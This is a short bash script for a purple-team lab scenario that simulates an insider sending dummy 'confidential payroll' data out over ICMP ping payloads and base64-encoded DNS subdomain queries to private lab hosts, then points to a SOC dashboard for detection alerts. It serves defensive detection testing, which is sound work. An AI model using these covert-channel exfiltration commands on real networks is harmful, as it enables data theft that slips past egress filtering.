#!/bin/bash
set -e

WEB_TARGET="172.20.20.20"
KALI_IP="172.20.10.100"

echo "========================================================================"
echo " [SCENARIO 10] Insider Threat: Data Exfiltration via DNS & ICMP Tunnels"
echo " (Modeled on Advanced Egress Filter Evasion & Covert Channels)"
echo " MITRE ATT&CK: T1048.003 (Exfiltration Over Alternative Protocol)"
echo "========================================================================"

echo "[*] Step 1: Simulating internal rogue user accessing payroll & customer data..."
EXFIL_DATA="CONFIDENTIAL_PAYROLL_Q4_CEO_BONUS_ACME_CORP_2026"
HEX_DATA=$(echo -n "$EXFIL_DATA" | xxd -p)

echo "[*] Data to exfiltrate: '$EXFIL_DATA' (Hex: $HEX_DATA)"
echo ""

echo "[*] Step 2: Tunneling data chunk 1 via ICMP Echo Request payload..."
ping -c 2 -p "$HEX_DATA" $WEB_TARGET > /dev/null 2>&1 || true
echo "[+] ICMP exfiltration packet transmitted."

echo ""
echo "[*] Step 3: Tunneling data chunk 2 via base64 encoded DNS subdomain lookup..."
B64_DATA=$(echo -n "$EXFIL_DATA" | base64 | tr -d '=')
echo "[*] Sending covert DNS Query: ${B64_DATA:0:30}.covert-exfil.purple.lab"
dig @172.20.20.10 "${B64_DATA:0:30}.covert-exfil.purple.lab" A +short > /dev/null 2>&1 || true
echo "[+] Covert DNS exfiltration query logged."

echo ""
echo "[+] Scenario 10 Complete. Check Blue SOC Dashboard (:8443) for DNS/ICMP anomaly alerts!"
